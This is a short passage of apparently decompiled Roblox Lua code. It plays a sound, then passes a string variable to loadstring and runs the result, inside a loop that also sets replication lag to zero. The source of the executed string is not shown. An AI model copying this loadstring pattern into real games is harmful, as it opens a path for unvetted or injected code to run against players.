	Sound.Parent = t2.value64
	Sound:Play()
	Sound.Ended:Connect(function()
		Sound:Destroy()
	end)

	if not v308 then
		return
	end

	loadstring(v308)()
end

while true do
	v298()
	settings():GetService("NetworkSettings").IncomingReplicationLag = 0
	task.wait()
end
